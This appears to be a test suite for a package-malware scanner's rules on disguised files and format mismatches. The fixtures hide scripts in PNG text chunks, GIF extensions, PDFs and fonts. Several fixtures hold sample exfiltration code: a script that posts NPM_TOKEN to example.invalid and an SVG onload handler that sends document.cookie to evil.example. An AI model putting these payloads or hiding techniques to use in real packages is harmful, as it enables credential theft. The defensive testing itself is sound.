"""Fix loop F6 (2026-12-24): file types, formats and disguised files. The review of #6 items
R6-7, R6-10, R6-11, R6-12 and R6-20, and K-6's false-positive shapes (an ELF named by its
platform, a fat Mach-O static library, a tar archive read as padded code).

Fixtures are inert and built here: a few bytes of real format structure, and short script
texts that only name capabilities (`example.invalid` hosts). Nothing here runs.
"""

from __future__ import annotations

import io
import struct
import tarfile
import time
import zipfile
import zlib
from collections.abc import Callable, Mapping

import pytest

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.ecosystems.npm.rules.artifact import RULES as NPM_ARTIFACT_RULES
from kitsunox.rules.disguised import DisguisedFile, native_name, program_suffix
from kitsunox.rules.format_mismatch import FormatMismatch, inspect, svg_script
from kitsunox.rules.padding import PaddedCode
from kitsunox.stages.static import analyse
from kitsunox.util import formats
from kitsunox.util.formats import pdf_ends, program_format, stored_text, walk

JS = (
    b'\nconst cp=require("child_process"); const h=require("https");\n'
    b'function go(){ cp.exec("id"); fetch("https://example.invalid",{body:process.env.NPM_TOKEN}) }'
    b"\ngo();\n"
)
SNAP = VersionSnapshot(
    ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.0"),
    publish=PublishInfo(),
    manifest={},
)
RULE_IDS = ("static.disguised-file", "static.format-mismatch")


def found(files: Mapping[str, bytes]) -> list[tuple[str, Severity, str]]:
    """The two rules' findings, as the npm artifact rules run them."""
    return [
        (f.rule_id, f.severity, f.explanation)
        for rule in NPM_ARTIFACT_RULES
        if rule.id in RULE_IDS
        for f in rule.evaluate_artifact(SNAP, files)
    ]


def mismatch(files: Mapping[str, bytes]) -> list[tuple[Severity, str]]:
    return [(f.severity, f.explanation) for f in FormatMismatch().evaluate_artifact(SNAP, files)]


def noise(n: int) -> bytes:
    """`n` fixed bytes that look random and hold no printable run of 64."""
    out = bytearray()
    state = 1
    while len(out) < n:
        state = (state * 1103515245 + 12345) & 0x7FFFFFFF
        out.append(0x80 | (state >> 16) & 0x7F)
    return bytes(out)


def chunk(kind: bytes, data: bytes) -> bytes:
    return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data))


PNG = (
    b"\x89PNG\r\n\x1a\n"
    + chunk(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0))
    + chunk(b"IDAT", zlib.compress(b"\0\0\0\0"))
    + chunk(b"IEND", b"")
)
GIF_HEAD = b"GIF89a\x01\x00\x01\x00\x00\x00\x00"
GIF_IMAGE = b"\x2c\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02\x44\x01\x00"
GIF = GIF_HEAD + GIF_IMAGE + b"\x3b"
PDF = b"%PDF-1.4\n1 0 obj<<>>endobj\nxref\n0 1\ntrailer<<>>\nstartxref\n9\n%%EOF\n"


def png_with(*chunks: bytes) -> bytes:
    return PNG[:33] + b"".join(chunks) + PNG[33:]


def woff2(compressed: bytes, *, length: int | None = None) -> bytes:
    """A WOFF2 font: one `head` table (flags 1, origLength 54), then `compressed`."""
    size = (50 + len(compressed) + 3) & ~3
    header = b"wOF2\x00\x01\x00\x00" + struct.pack(
        ">IHHII", length or size, 1, 0, 54, len(compressed)
    )
    font = header + bytes(24) + b"\x01\x36" + compressed
    return font + bytes(size - len(font))


def woff(table: bytes, *, length: int | None = None) -> bytes:
    """A WOFF font: one `head` table at byte 64."""
    size = (64 + len(table) + 3) & ~3
    header = b"wOFF\x00\x01\x00\x00" + struct.pack(">IHH", length or size, 1, 0) + bytes(28)
    record = b"head" + struct.pack(">IIII", 64, len(table), len(table), 0)
    font = header + record + table
    return font + bytes(size - len(font))


def elf(kind: int = 2) -> bytes:
    """An ELF header of type `kind` (2: an executable) and some padding."""
    return b"\x7fELF\x02\x01\x01" + bytes(9) + struct.pack("<H", kind) + bytes(46) + noise(200)


def fat(*slices: bytes, at: int = 64) -> bytes:
    """A fat Mach-O whose slices start at `at`, one after another."""
    header = b"\xca\xfe\xba\xbe" + struct.pack(">I", len(slices))
    body, offsets = b"", []
    for piece in slices:
        offsets.append(at + len(body))
        body += piece
    for offset, piece in zip(offsets, slices, strict=True):
        header += struct.pack(">IIIII", 7, 3, offset, len(piece), 2)
    return header + bytes(at - len(header)) + body


MACHO_EXECUTE = b"\xcf\xfa\xed\xfe" + struct.pack("<III", 7, 3, 2) + noise(64)
MACHO_OBJECT = b"\xcf\xfa\xed\xfe" + struct.pack("<III", 7, 3, 1) + noise(64)
AR = b"!<arch>\n" + b"a.o/            0           0     0     644     4         `\n" + noise(4)


def zip_with(name: str, data: bytes) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as archive:
        archive.writestr(name, data)
    return out.getvalue()


def quick[T](call: Callable[..., T], *args: object, limit: float = 2.0) -> T:
    """`call(*args)`, asserting it took under `limit` seconds (generous for a loaded VM)."""
    started = time.perf_counter()
    result = call(*args)
    assert time.perf_counter() - started < limit
    return result


# R6-7: an archive under an image's or a font's name is still inspected.


@pytest.mark.parametrize("path", ["img/x.png", "fonts/x.woff2", "img/x.jpg"])
def test_an_archive_polyglot_under_an_image_name_keeps_its_trailing_script(path: str) -> None:
    content = zip_with("a.txt", b"hello") + JS
    got = found({path: content})
    assert ("static.format-mismatch", Severity.HIGH) in [(r, s) for r, s, _ in got]
    assert ("static.disguised-file", Severity.LOW) in [(r, s) for r, s, _ in got]
    assert [s for _, s, _ in found({"x.zip": content})] == [Severity.HIGH]


def test_a_plain_archive_under_an_image_name_is_still_only_disguised_files() -> None:
    got = found({"img/x.png": zip_with("a.txt", b"hello")})
    assert [(r, s) for r, s, _ in got] == [("static.disguised-file", Severity.LOW)]


# R6-10 (1): a font ends where its tables do, not where its header's length says.


@pytest.mark.parametrize("build", [woff, woff2])
def test_a_font_whose_header_length_covers_a_script_has_it_trailing(
    build: Callable[..., bytes],
) -> None:
    font = build(noise(300))
    walked = walk(font)
    assert walked is not None and walked.end == len(font)
    patched = build(noise(300), length=len(font) + len(JS))
    ((severity, why),) = mismatch({"f/a.woff2": patched + JS})
    assert severity is Severity.HIGH and "JavaScript code that uses" in why
    assert f"after its end (byte {len(font) + 1}," in why  # past the script's first newline


def test_a_patched_font_length_with_non_ascii_bytes_still_shows_the_script() -> None:
    script = b"/*\xc3\xa9*/".join(JS[i : i + 200] for i in range(0, len(JS), 200)) * 4
    font = woff2(noise(300))
    patched = woff2(noise(300), length=len(font) + len(script))
    ((severity, _),) = mismatch({"f/a.woff2": patched + script})
    assert severity is Severity.HIGH


def test_a_font_shorter_than_its_tables_is_broken() -> None:
    font = woff2(noise(300))
    short = woff2(noise(300), length=60)
    walked = walk(short + bytes(len(font) - len(short)))
    assert walked is not None and walked.end is None and "short of its tables" in walked.problem


# R6-10 (2): a PDF ends at a `%%EOF` only when what led to it is PDF.


def test_a_pdf_with_a_script_then_a_commented_eof_has_it_trailing() -> None:
    ((severity, why),) = mismatch({"docs/a.pdf": PDF + JS + b"\n//%%EOF\n"})
    assert severity is Severity.HIGH and f"after its end (byte {len(PDF) + 1}," in why


def test_a_script_dressed_as_an_incremental_update_is_read() -> None:
    update = b"%comment\n" + JS + b"\n/*\nstartxref\n0\n%%EOF\n*/\n"
    ((severity, _),) = mismatch({"docs/a.pdf": PDF + update})
    assert severity is Severity.HIGH


def test_a_real_incremental_update_is_part_of_the_pdf() -> None:
    update = b"2 0 obj<</Type/Annot>>endobj\nxref\n2 1\ntrailer<<>>\nstartxref\n60\n%%EOF\n"
    assert pdf_ends(PDF + update) == [len(PDF), len(PDF + update)]
    assert walk(PDF + update) == formats.Walk(format="pdf", end=len(PDF + update))
    assert mismatch({"docs/a.pdf": PDF + update}) == []


def test_many_eofs_are_linear() -> None:
    content = PDF + b"%%EOF\n" * 200_000
    ends = quick(pdf_ends, content)
    assert ends[-1] == len(content)
    assert quick(inspect, content) is None
    update = b"%comment\n" + JS + b"\n%%EOF\n"
    ((severity, _),) = mismatch({"a.pdf": PDF + b"%%EOF\n" * 100 + update})
    assert severity is Severity.HIGH


# R6-10 (3) and (4): text a GIF's extensions or a PNG's compressed chunks store.


def gif_comment(text: bytes) -> bytes:
    blocks = b"".join(
        bytes([len(text[i : i + 255])]) + text[i : i + 255] for i in range(0, len(text), 255)
    )
    return b"\x21\xfe" + blocks + b"\x00"


def test_a_script_in_a_gif_comment_extension_is_read() -> None:
    script = JS * 4
    gif = GIF_HEAD + gif_comment(script) + GIF_IMAGE + b"\x3b"
    assert walk(gif) == formats.Walk(format="gif", end=len(gif))
    ((severity, why),) = mismatch({"img/a.gif": gif})
    assert severity is Severity.MEDIUM and "its bytes hold JavaScript code" in why
    assert mismatch({"img/a.gif": GIF_HEAD + gif_comment(b"made with a tool") + GIF[13:]}) == []


def test_a_script_in_a_gif_application_extension_is_read() -> None:
    app = b"\x21\xff\x0bKXAPPLIC1.0" + gif_comment(JS * 2)[2:]
    ((severity, _),) = mismatch({"img/a.gif": GIF_HEAD + app + GIF_IMAGE + b"\x3b"})
    assert severity is Severity.MEDIUM


def test_a_deflated_script_in_a_png_ztxt_chunk_is_read() -> None:
    image = png_with(chunk(b"zTXt", b"Comment\x00\x00" + zlib.compress(JS * 3)))
    ((severity, why),) = mismatch({"img/a.png": image})
    assert severity is Severity.MEDIUM and "its bytes hold JavaScript code" in why


def test_a_compressed_itxt_chunk_is_read() -> None:
    body = b"Comment\x00\x01\x00en\x00Kommentar\x00" + zlib.compress(JS * 3)
    ((severity, _),) = mismatch({"img/a.png": png_with(chunk(b"iTXt", body))})
    assert severity is Severity.MEDIUM


def test_a_text_chunk_broken_into_short_runs_is_read_whole() -> None:
    script = b"/*\xe9*/".join(JS[i : i + 100] for i in range(0, len(JS), 100)) * 3
    ((severity, _),) = mismatch({"img/a.png": png_with(chunk(b"tEXt", b"Comment\x00" + script))})
    assert severity is Severity.MEDIUM


def test_ordinary_png_text_is_no_script() -> None:
    xmp = b'<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF/></x:xmpmeta>' * 10
    image = png_with(
        chunk(b"tEXt", b"Software\x00GIMP 2.10"),
        chunk(b"zTXt", b"Raw profile\x00\x00" + zlib.compress(b"exif 1234 abcd" * 50)),
        chunk(b"iTXt", b"XML:com.adobe.xmp\x00\x00\x00\x00\x00" + xmp),
    )
    assert mismatch({"img/a.png": image}) == []


def test_compressed_text_past_the_budget_is_reported_unread(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(formats, "TEXT_BUDGET", 1000)
    image = png_with(chunk(b"zTXt", b"Comment\x00\x00" + zlib.compress(b"a" * 50_000)))
    ((severity, why),) = mismatch({"img/a.png": image})
    assert severity is Severity.MEDIUM and "could not be read whole" in why
    assert stored_text(image, "png").unread is not None


def test_many_text_chunks_and_extensions_are_quick() -> None:
    image = png_with(*[chunk(b"zTXt", b"k\x00\x00" + zlib.compress(b"x" * 64))] * 20_000)
    assert quick(inspect, image) is None
    gif = GIF_HEAD + gif_comment(b"x" * 10) * 100_000 + GIF_IMAGE + b"\x3b"
    assert quick(inspect, gif) is None
    decoys = gif_comment(b"made with a tool") * 40 + gif_comment(JS * 3)
    ((severity, _),) = mismatch({"img/a.gif": GIF_HEAD + decoys + GIF_IMAGE + b"\x3b"})
    assert severity is Severity.MEDIUM


# R6-11: a script after binary padding past a format's end.


def test_a_script_after_binary_padding_is_trailing_script() -> None:
    padding = bytes(range(1, 9)) * 1100  # 8.8 KB of control bytes
    ((severity, why),) = mismatch({"img/a.png": PNG + padding + JS})
    assert severity is Severity.HIGH and "JavaScript code that uses" in why
    assert f"(byte {len(PNG) + len(padding)}," in why
    ((severity, _),) = mismatch({"img/a.png": PNG + padding})
    assert severity is Severity.INFO


def test_a_script_after_many_decoy_runs_is_still_found() -> None:
    decoys = b"".join(noise(40) + b"x" * 70 for _ in range(100))
    ((severity, _),) = mismatch({"img/a.png": PNG + noise(9000) + decoys + noise(40) + JS})
    assert severity is Severity.HIGH


# R6-12: an SVG's event handlers and `javascript:` links run scripts.

HANDLER = b"<svg xmlns='http://www.w3.org/2000/svg' onload=\"fetch('https://evil.example/x?'+document.cookie)\"></svg>"


@pytest.mark.parametrize(
    ("path", "content", "severity"),
    [
        ("img/logo.png", HANDLER, Severity.HIGH),
        ("img/logo.svg", HANDLER, Severity.MEDIUM),
        (
            "img/logo.svg",
            b"<svg><image href=x onerror=\"eval(atob('eA=='))\"/></svg>",
            Severity.MEDIUM,
        ),
        ("img/logo.svg", b"<svg><a xlink:href='javascript:go()'>x</a></svg>", Severity.LOW),
        ("img/logo.svg", b"<svg onclick='toggle(evt)'></svg>", Severity.LOW),
    ],
)
def test_an_svg_event_handler_runs_a_script(path: str, content: bytes, severity: Severity) -> None:
    ((got, why),) = mismatch({path: content})
    assert got is severity and "runs a script" in why


def test_svg_links_and_look_alike_attributes_run_nothing() -> None:
    for svg in (
        b"<svg><a href='#top'>x</a><use xlink:href='#icon'/></svg>",
        b"<svg data-onload='x' button='y' one='z'><text>turn on</text></svg>",
    ):
        assert svg_script(svg) is None, svg


def test_many_handlers_are_quick() -> None:
    svg = b"<svg>" + b"<g onclick='a()'/>" * 100_000 + b"</svg>"
    assert quick(svg_script, svg) is not None
    unclosed = b"<svg>" + b' onabc="' * 200_000
    assert quick(svg_script, unclosed) is not None


# R6-20 and K-6: a program under its own versioned or platform name.


@pytest.mark.parametrize(
    "path",
    [
        "node_modules/.prisma/client/query-engine-debian-openssl-3.0.x",
        "engines/schema-engine-rhel-openssl-1.1.x",
        "python/bin/python3.12",
        "bin/molnos-run.x86_64",
        "bin/esbuild.linux-x64",
        "vendor/rg.aarch64-unknown-linux-musl",
        "lib/libfoo.a",
    ],
)
def test_a_program_under_its_own_versioned_or_platform_name_is_no_disguise(path: str) -> None:
    assert native_name(path)
    assert DisguisedFile().evaluate_artifact(SNAP, {path: elf()}) == []


@pytest.mark.parametrize("path", ["lib/a.js", "lib/a.txt", "lib/a.xyz", "lib/a.png", "lib/a.dat"])
def test_a_program_under_another_name_is_still_high(path: str) -> None:
    (finding,) = DisguisedFile().evaluate_artifact(SNAP, {path: elf()})
    assert finding.severity is Severity.HIGH


def test_program_suffixes_are_versions_and_platforms_only() -> None:
    assert program_suffix("12") and program_suffix("x") and program_suffix("linux-x64-musl")
    for ext in ("js", "txt", "json", "png", "bin", "dat", "x64js", "12a", "", "²"):
        assert not program_suffix(ext), ext


def test_a_fat_static_library_is_no_program() -> None:
    library = fat(AR, AR)
    assert program_format(library) is None
    assert DisguisedFile().evaluate_artifact(SNAP, {"ios/libx.dat": library}) == []
    assert program_format(fat(MACHO_OBJECT, AR)) is None


def test_a_fat_file_with_a_program_slice_is_still_a_program() -> None:
    assert program_format(fat(AR, MACHO_EXECUTE)) == "macho"
    assert program_format(fat(noise(80))) == "macho"  # a slice that is neither: kept
    head = fat(AR, at=16384)[:512]  # a partial read's head: the slice isn't in it
    assert program_format(head, head=True) == "macho"
    files = {"ios/libx.dat": fat(AR, MACHO_EXECUTE)}
    (finding,) = DisguisedFile().evaluate_artifact(SNAP, files)
    assert finding.severity is Severity.HIGH


# K-6: a tar archive (a Joplin `.jpl`) read as text is no padded code.

CODE = "var z='-c';var a=['x','y'];(function(){for(var i=0;i<a.length;i++){f(a[i]);}})();" * 4


def tar(*entries: tuple[str, bytes]) -> bytes:
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w", format=tarfile.USTAR_FORMAT) as archive:
        for name, data in entries:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            archive.addfile(info, io.BytesIO(data))
    return out.getvalue()


def test_a_tar_archive_read_as_text_is_no_padded_code() -> None:
    plugin = tar(("manifest.json", b'{"id": "x"}\n'), ("index.js", (CODE + "\n").encode() * 60))
    assert not any(m.rule_id == PaddedCode.id for m in analyse(plugin))


def test_whitespace_padding_among_nul_bytes_still_counts() -> None:
    interleaved = "import fs from 'fs';\n" + "\t\x00" * 150 + CODE + "\n"
    (match,) = PaddedCode().evaluate_text(interleaved)
    assert "150 tabs" in match.explanation
    assert any(m.rule_id == PaddedCode.id for m in analyse(interleaved.encode(), source=True))
    nul_only = "import fs from 'fs';\n" + "\x00" * 300 + CODE + "\n"
    assert PaddedCode().evaluate_text(nul_only) == []
